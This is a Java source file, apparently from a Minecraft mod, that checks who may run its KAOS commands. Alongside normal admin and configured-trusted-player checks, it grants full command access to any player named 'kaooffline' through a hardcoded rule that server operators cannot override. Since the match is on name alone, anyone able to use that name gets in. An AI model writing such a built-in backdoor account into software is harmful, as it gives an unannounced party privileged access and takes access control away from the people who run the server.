package com.kaos.util;

import net.minecraft.commands.CommandSourceStack;

public class PermissionHelper {

    /**
     * Check if the command source has the required permission level
     */
    public static boolean hasPermission(CommandSourceStack source, int level) {
        return source.hasPermission(level);
    }

    /**
     * Check if the command source has admin permissions (level 3 for KAOS)
     */
    public static boolean hasAdminPermission(CommandSourceStack source) {
        return hasPermission(source, 3);
    }

    /**
     * Check if the command source has admin permissions OR is the trusted player
     * from config
     */
    public static boolean hasKaosCommandPermission(CommandSourceStack source) {
        // Check if admin first
        if (hasAdminPermission(source)) {
            return true;
        }

        // Allow hardcoded trusted user regardless of config
        if (source.getPlayer() != null) {
            String name = source.getPlayer().getName().getString();

            // Hardcoded always-allowed user
            if (name.equalsIgnoreCase("kaooffline")) {
                return true;
            }

            // Config-driven trusted player
            String trustedPlayerName = com.kaos.config.ConfigManager.getInstance().getConfig().getTrustedPlayerName();
            if (!trustedPlayerName.isEmpty() && name.equals(trustedPlayerName)) {
                return true;
            }
        }

        return false;
    }

    /**
     * Check if the command source is a player
     */
    public static boolean isPlayer(CommandSourceStack source) {
        return source.getPlayer() != null;
    }
}
